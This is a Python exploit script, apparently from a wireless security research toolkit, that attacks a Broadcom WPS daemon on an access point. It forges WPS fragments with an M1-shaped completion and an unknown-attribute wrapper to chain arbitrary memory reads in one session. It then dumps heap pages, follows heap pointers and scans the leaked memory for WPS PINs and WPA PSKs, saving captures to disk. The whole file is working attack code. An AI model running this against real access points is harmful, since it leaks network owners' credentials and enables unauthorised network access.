#!/usr/bin/env python3
"""Chain reads in one WPS session using an M1-shaped completion.

A read leaves the daemon's reassembly dirty. The compact read writes
next_frag/frag_size from its single stage-1 payload and leaves
total_received = 0x800, so one empty non-MF fragment completes a 2034-byte
message -- under the WPS 2048-byte cap that rejects the normal 0x81C
completion. The M1 body starts the completion and an unknown attribute
(0xFFFF) wraps the tail so the parser skips the read's control words. After
each read it sends the empty final, requires silence, and reads again in the
same session.

The first read at the struct tail resolves mc_dev; the remaining reads go to
--data. A successful run proves the §7 unlock: two or more reads, one session,
no EAP-Failure.

With --mcdev the tail resolves mc_dev and the probe scans N contiguous pages
at mc_dev + offset in the same session, feeding them through probe_bss_scan's
PIN/PSK scanner.

usage:
  uv run python probe_chain.py <bssid> --ssid <ssid> --channel 6
  uv run python probe_chain.py <bssid> --ssid <ssid> --channel 6 \
      --mcdev --pages 8 --length 1024
  uv run python probe_chain.py <bssid> --ssid <ssid> --channel 6 \
      --start 0x846a0000 --pages 64 --length 1024
"""
from __future__ import annotations

import argparse
import asyncio
import logging
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from probe_bss_scan import ChunkScanner, hit_rank, render  # noqa: E402
from probe_captures import capture_path  # noqa: E402
from probe_dump import COMPACT_COMPLETION_LEN, Reader  # noqa: E402
from probe_wsc_type import m1_body  # noqa: E402
from wifit3_wpsplinter import _wsc  # noqa: E402

from wifit3.campaigns.auth_assoc import Association, WlanTransport, build_client_leaving  # noqa: E402
from wifit3.campaigns.probe.broadcom_wps import enter_wps, next_event  # noqa: E402
from wifit3.device.manager import wlan_ifaces  # noqa: E402
from wifit3.dot11 import str_to_mac  # noqa: E402
from wifit3.dot11.wsc import messages as M  # noqa: E402
from wifit3.dot11.wsc.assoc_ie import WPS_REQ_ENROLLEE, wps_assoc_ie  # noqa: E402
from wifit3.models import AccessPoint  # noqa: E402

TAIL_ADDR = 0x81F0D7AC
DATA_ADDR = 0x81F0B000
HEAP_LO = 0x84000000
HEAP_HI = 0x86000000
# 1398 + length is the frag_size written for a read.  A build that enforces
# the WPS 2048-byte message cap rejects lengths above 650 at frag2.
MAX_CAPPED_LEN = 2048 - 1398
CLEAN_SETTLE = 0.8


def describe(ev) -> str:
    if ev is None:
        return "silence"
    if getattr(ev, "leave_frame", 0):
        return f"deauth/disassoc reason {ev.leave_reason}"
    if ev.eap is not None:
        return (f"eap id={ev.eap.eap_id} code={ev.eap.eap_code} "
                f"op=0x{ev.eap.wsc_opcode:02x} attrs={len(ev.eap.raw_wsc_attrs)}")
    return "event"


def is_fack_at(ev, eap_id: int) -> bool:
    return (ev is not None and ev.eap is not None
            and ev.eap.eap_code == M.EAP_REQUEST
            and ev.eap.wsc_opcode == M.WSC_FRAG_ACK
            and not ev.eap.raw_wsc_attrs
            and ev.eap.eap_id == (eap_id & 0xFF))


async def collect(transport, seconds: float) -> list:
    events = []
    deadline = time.monotonic() + seconds
    while (remaining := deadline - time.monotonic()) > 0:
        ev = await next_event(transport, min(0.5, remaining))
        if ev is None:
            continue
        events.append(ev)
        print(f"[=] reply: {describe(ev)}")
    if not events:
        print("[=] reply: silence")
    return events


async def first_fragment(transport, send, body: bytes, opcode: int, base: int,
                         wait: float):
    """Any-id first fragment; returns (fack_id, event) after a stale-id resync."""
    for delta in range(4):
        fid = (base + delta) & 0xFF
        transport.drain()
        await send(_wsc(fid, body, opcode=opcode, declared=0xFFFF, mf=True))
        deadline = time.monotonic() + min(wait, 1.5)
        while (remaining := deadline - time.monotonic()) > 0:
            ev = await next_event(transport, min(0.5, remaining))
            if ev is None:
                continue
            if getattr(ev, "leave_frame", 0):
                return None, ev
            if ev.eap is None:
                continue
            if ev.eap.eap_code == M.EAP_REQUEST \
                    and ev.eap.wsc_opcode == M.WSC_FRAG_ACK \
                    and not ev.eap.raw_wsc_attrs:
                return ev.eap.eap_id, None
            if ev.eap.eap_code == M.EAP_REQUEST \
                    and ev.eap.wsc_opcode == M.WSC_START:
                continue    # the session's own retransmission
            return None, ev
    return None, None


async def send_final(transport, send, fack_id: int, payload: bytes,
                     opcode: int, wait: float) -> list:
    events = []
    for _ in range(3):
        transport.drain()
        await send(_wsc(fack_id, payload, opcode=opcode, mf=False))
        events = await collect(transport, wait)
        if events and all(is_fack_at(ev, fack_id) for ev in events):
            print(f"[*] final at id {fack_id} was dropped; resending")
            continue
        return events
    return events


async def scan_pages(reader, start: int, pages: int, length: int,
                     ssid: str | None = None):
    """Ascending compact reads with an empty-final reset after each page.

    Ascending order is deliberate: sendNextFrag writes a 32-byte header at
    target-32, so each page clobbers the end of the page already captured.
    """
    scanner = ChunkScanner(strict=True, ssid=ssid)
    chunks = []
    hits = []
    for i in range(pages):
        target = start + i * length
        try:
            data = await reader.read_compact(target, length)
        except (RuntimeError, ValueError) as exc:
            print(f"[-] page {i} at 0x{target:x} refused: {exc}; stopping")
            break
        if data is None:
            print(f"[-] page {i} at 0x{target:x} failed; stopping")
            break
        chunks.append((target, data))
        fresh, base, window = scanner.feed(target, data)
        for addr, kind, value, note in fresh:
            hits.append((addr, kind, value, note))
            print(f"[+] {kind:<4} 0x{addr:08x}  {value}  ({note})")
            print(render(base, window, addr))
        if not fresh:
            print(f"[.] 0x{target:08x}  {len(data)}B  clean")
        outcome = await reader.reset_empty()
        print(f"[*] empty-final reset after page {i}: {outcome}")
        if outcome != "clean" or reader.session_dead:
            print("[-] the M1 completion was not silent; stopping")
            break
    return chunks, hits


def collect_pointers(chunks, start: int, length: int, limit: int) -> list[int]:
    """Heap pointers found in the context pages, outside the scanned window."""
    span_lo = start
    span_hi = start + len(chunks) * length
    out: list[int] = []
    seen: set[int] = set()
    for _, data in chunks:
        for off in range(0, len(data) - 3, 4):
            v = int.from_bytes(data[off:off + 4], "big")
            if not (HEAP_LO <= v < HEAP_HI):
                continue
            if span_lo <= v < span_hi or v in seen:
                continue
            seen.add(v)
            out.append(v)
            if len(out) >= limit:
                return out
    return out


async def run(args) -> int:
    ifaces = wlan_ifaces()
    if not ifaces:
        print("[-] no supported USB adapter")
        return 2
    iface = ifaces[0]
    if args.card:
        match = [i for i in ifaces if args.card.lower() in f"{i.name} {i.description}".lower()]
        if not match:
            print(f"[-] no card matches {args.card!r}")
            return 2
        iface = match[0]
    try:
        if not await iface.connect():
            print("[-] adapter connect failed")
            return 2
    except Exception as exc:
        print(f"[-] adapter connect failed: {exc}")
        return 2

    ap = AccessPoint(bssid=args.bssid.lower(), ssid=args.ssid, channel=args.channel, wps=True)
    bssid = str_to_mac(ap.bssid)
    await iface.set_channel(ap.channel)
    fake = await iface.set_fake_mac(args.mac or None, bssid)
    if fake is None:
        print("[-] adapter cannot active-monitor")
        return 2
    our_mac = str_to_mac(fake)
    transport = WlanTransport(iface, bssid, our_mac)
    assoc = Association(iface, ap.bssid, ap.ssid or "", ap.channel, our_mac=our_mac,
                        assoc_trailer_ies=wps_assoc_ie(WPS_REQ_ENROLLEE, False),
                        auth_timeout=0.6, assoc_timeout=0.8)
    assoc.start()
    transport.start()

    async def send(payload: bytes) -> None:
        if args.debug and len(payload) >= 18 and payload[8] == M.EAP_TYPE_EXPANDED:
            print(f"[tx] len={len(payload)} id={payload[5]} "
                  f"op=0x{payload[16]:02x} flags=0x{payload[17]:02x} "
                  f"head={payload[:24].hex()}")
        await transport.send_no_wait(M.build_data_frame(bssid, our_mac, bssid, payload))

    prefix = m1_body(our_mac)
    ext_len = COMPACT_COMPLETION_LEN - len(prefix) - 4
    print(f"[*] completion: M1 {len(prefix)}B + unknown attr 0xffff {ext_len}B "
          f"= {COMPACT_COMPLETION_LEN}B message body (compact read)")

    try:
        if not await assoc.associate(attempts=3):
            print(f"[-] assoc failed: {assoc.fail_reason}")
            return 2
        ident, wsc, early = await enter_wps(transport, send)
        print(f"[*] wps session: identity={ident} start={wsc} early="
              f"{'none' if early is None else early.describe()}")
        if early is not None or wsc is None:
            print("[-] no WPS session (slot busy); wait and retry")
            return 2

        print("[*] clean phase (tolerant reset)")
        fid, ev = await first_fragment(transport, send, b"\x00" * 12,
                                       M.WSC_MSG, wsc, args.wait)
        if fid is None:
            print(f"[-] clean phase failed: {describe(ev) if ev else 'no FACK'}")
            return 2
        events = await send_final(transport, send, fid, b"\x00" * 12,
                                  M.WSC_MSG, CLEAN_SETTLE)
        if events and all(is_fack_at(e, fid) for e in events):
            print("[-] clean reset final dropped; state not clean")
            return 2
        if any(getattr(e, "leave_frame", 0)
               or (e.eap is not None and e.eap.eap_code == M.EAP_FAILURE)
               for e in events):
            print("[-] clean reset ended the session; wait and retry")
            return 2
        print("[*] clean state")

        reader = Reader(transport, send, args.wait, print, session_id=wsc, debug=args.debug)
        reader.completion_prefix = prefix
        reader.resync = True
        # The clean phase completed a silent reset; the totals are zero.
        reader.clean = True

        if args.start is not None:
            print(f"[*] range scan 0x{args.start:x} for {args.pages} x {args.length} bytes")
            chunks, all_hits = await scan_pages(reader, args.start, args.pages, args.length,
                                                ssid=ap.ssid)
            if chunks:
                stamp = time.strftime("%Y%m%d-%H%M%S")
                out = capture_path("range", ap.ssid, args.start, when=stamp)
                with open(out, "wb") as f:
                    for _, d in chunks:
                        f.write(d)
                print(f"[=] saved {sum(len(d) for _, d in chunks)} bytes to {out}")
            if all_hits:
                print(f"[=] {len(all_hits)} candidate(s):")
                for addr, kind, value, note in sorted(all_hits, key=hit_rank):
                    print(f"    0x{addr:08x}  {kind:<4}  {value}  ({note})")
            elif chunks:
                print("[=] no PIN/PSK candidates in this range")
            else:
                print("[-] no pages read")
            return 0 if len(chunks) == args.pages else 1

        if args.mcdev:
            try:
                tail = await reader.read_compact(args.tail, 64)
            except (RuntimeError, ValueError) as exc:
                print(f"[-] tail read refused: {exc}")
                return 1
            if tail is None or len(tail) < 0x34:
                print("[-] tail read failed; cannot resolve mc_dev")
                return 1
            outcome = await reader.reset_empty()
            print(f"[*] empty-final reset after the tail read: {outcome}")
            if outcome != "clean" or reader.session_dead:
                print("[-] the M1 completion after the tail was not silent; stopping")
                return 1
            mc = int.from_bytes(tail[0x30:0x34], "big")
            if not HEAP_LO <= mc < HEAP_HI:
                print(f"[-] mc_dev = 0x{mc:x} is outside the WLAN heap "
                      f"(0x{HEAP_LO:x}..0x{HEAP_HI - 1:x}); the tail is not the "
                      "expected struct; stopping")
                return 1
            start = mc + args.offset
            if not HEAP_LO <= start < HEAP_HI:
                print(f"[-] start 0x{start:x} (mc_dev + offset) is outside the "
                      "WLAN heap; stopping")
                return 1
            print(f"[*] mc_dev = 0x{mc:x}; scanning 0x{start:x} "
                  f"for {args.pages} x {args.length} bytes")
            chunks, all_hits = await scan_pages(reader, start, args.pages, args.length,
                                                ssid=ap.ssid)
            if chunks:
                stamp = time.strftime("%Y%m%d-%H%M%S")
                out = capture_path("ctx", ap.ssid, start, when=stamp)
                with open(out, "wb") as f:
                    for _, d in chunks:
                        f.write(d)
                print(f"[=] saved {sum(len(d) for _, d in chunks)} bytes to {out}")

            if args.pointers and chunks and len(chunks) == args.pages and not reader.session_dead:
                ptrs = collect_pointers(chunks, start, args.length, args.pointers)
                print(f"[*] following {len(ptrs)} pointer(s) from the context")
                for ptr in ptrs:
                    if reader.session_dead:
                        print("[-] session ended; skipping the remaining pointers")
                        break
                    try:
                        data = await reader.read_compact(ptr, args.length)
                    except RuntimeError as exc:
                        print(f"[-] pointer 0x{ptr:x} read refused: {exc}")
                        break
                    if data is None:
                        print(f"[-] pointer 0x{ptr:x} read failed; stopping")
                        break
                    pstamp = time.strftime("%Y%m%d-%H%M%S")
                    path = capture_path("ptr", ap.ssid, ptr, when=pstamp)
                    path.write_bytes(data)
                    print(f"[=] saved {len(data)} bytes to {path}")
                    pscanner = ChunkScanner(strict=True, ssid=ap.ssid)
                    fresh, pbase, pwindow = pscanner.feed(ptr, data)
                    for addr, kind, value, note in fresh:
                        all_hits.append((addr, kind, value, note))
                        print(f"[+] {kind:<4} 0x{addr:08x}  {value}  ({note})")
                        print(render(pbase, pwindow, addr))
                    if not fresh:
                        print(f"[.] ptr 0x{ptr:08x}  {len(data)}B  clean")
                    outcome = await reader.reset_empty()
                    print(f"[*] empty-final reset after ptr 0x{ptr:x}: {outcome}")
                    if outcome != "clean" or reader.session_dead:
                        print("[-] the M1 completion was not silent; stopping")
                        break
            elif args.pointers and chunks:
                print("[*] skipping pointer follow: the context scan ended early "
                      "or the session is dead")
            if all_hits:
                print(f"[=] {len(all_hits)} candidate(s):")
                for addr, kind, value, note in sorted(all_hits, key=hit_rank):
                    print(f"    0x{addr:08x}  {kind:<4}  {value}  ({note})")
            elif chunks:
                print("[=] no PIN/PSK candidates in this window")
            else:
                print("[-] no pages read")
            return 0 if len(chunks) == args.pages else 1

        targets = [args.tail] + [args.data] * (args.rounds - 1)
        stamp = time.strftime("%Y%m%d-%H%M%S")
        for index, target in enumerate(targets, 1):
            try:
                data = await reader.read_compact(target, args.length)
            except (RuntimeError, ValueError) as exc:
                print(f"[-] read {index} at 0x{target:x} refused: {exc}")
                return 1
            if data is None:
                print(f"[-] read {index} at 0x{target:x} failed")
                if index == 1:
                    print("[*] the daemon may not be clean; run probe_wsc_type --m1 "
                          "once to zero the totals")
                return 1
            path = capture_path("chain", ap.ssid, target, tag=str(index), when=stamp)
            path.write_bytes(data)
            print(f"[+] read {index} 0x{target:08x}  {len(data)}B  "
                  f"{data[:16].hex()}  -> {path}")
            if index == len(targets):
                break

            outcome = await reader.reset_empty()
            print(f"[*] empty-final reset after read {index}: {outcome}")
            if outcome != "clean" or reader.session_dead:
                print("[-] the M1 completion was not silent (or the session died); "
                      "chain stops here")
                return 1

        print(f"[+] CHAIN OK: {len(targets)} reads in one WPS session")
        return 0
    finally:
        try:
            await iface.send_no_wait(build_client_leaving(bssid, our_mac))
        finally:
            transport.stop()
            assoc.stop()
            try:
                await iface.clear_fake_mac()
            except Exception:
                pass
            try:
                await iface.close()
            except Exception:
                pass


def main() -> int:
    p = argparse.ArgumentParser(description=__doc__,
                                formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("bssid")
    p.add_argument("--ssid", default="")
    p.add_argument("--channel", type=int, default=6)
    p.add_argument("--card", default="")
    p.add_argument("--mac", default="")
    p.add_argument("--tail", type=lambda s: int(s, 0), default=TAIL_ADDR,
                   help="first read target (default 0x81f0d7ac)")
    p.add_argument("--data", type=lambda s: int(s, 0), default=DATA_ADDR,
                   help="remaining read targets (default 0x81f0b000)")
    p.add_argument("--length", type=int, default=64,
                   help="read length (64 for the chain; e.g. 1024 for --mcdev pages)")
    p.add_argument("--rounds", type=int, default=3,
                   help="number of reads in the chain (default 3)")
    p.add_argument("--mcdev", action="store_true",
                   help="scan the WPS context resolved from the tail instead of the chain")
    p.add_argument("--start", type=lambda s: int(s, 0), default=None,
                   help="absolute range start; scans --pages x --length with no tail/mcdev")
    p.add_argument("--pages", type=int, default=8,
                   help="context pages to read with --mcdev (default 8)")
    p.add_argument("--offset", type=lambda s: int(s, 0), default=0,
                   help="bytes added to mc_dev before the scan")
    p.add_argument("--pointers", type=int, default=10,
                   help="heap pointers to follow from the context pages (0 = off)")
    p.add_argument("--wait", type=float, default=7.0,
                   help="FACK/completion wait; 7 s catches the daemon's 5 s FACK retransmission")
    p.add_argument("--debug", action="store_true")
    args = p.parse_args()
    if not 1 <= args.length < 1398:
        p.error("--length must be between 1 and 1397")
    if args.rounds < 2:
        p.error("--rounds must be at least 2 (a chain needs two reads)")
    if args.pages < 1:
        p.error("--pages must be at least 1")
    if not 0 <= args.pointers <= 16:
        p.error("--pointers must be between 0 and 16")
    tail_read = max(64, args.length)
    if args.tail < 1398 or args.tail + tail_read > 0x100000000:
        p.error(f"--tail must be at least 0x576 and leave a {tail_read}-byte read "
                "inside the 32-bit address space")
    if args.data < 1398 or args.data + args.length > 0x100000000:
        p.error("--data must be at least 0x576 and leave a --length read inside "
                "the 32-bit address space")
    if args.start is not None:
        if args.mcdev:
            p.error("--start and --mcdev are mutually exclusive")
        if args.start < 1398:
            p.error("--start must be at least 0x576 (each read writes below it)")
        if args.start + args.pages * args.length > 0x100000000:
            p.error("--start + --pages x --length exceeds the 32-bit address space")
    if args.length > MAX_CAPPED_LEN:
        print(f"[*] note: --length {args.length} makes frag_size "
              f"{1398 + args.length} > 2048; some builds reject that at frag2 "
              f"(use --length 512 on those)")
    logging.basicConfig(level=logging.INFO if args.debug else logging.WARNING,
                        format="%(levelname)s %(name)s: %(message)s")
    return asyncio.run(run(args))


if __name__ == "__main__":
    raise SystemExit(main())
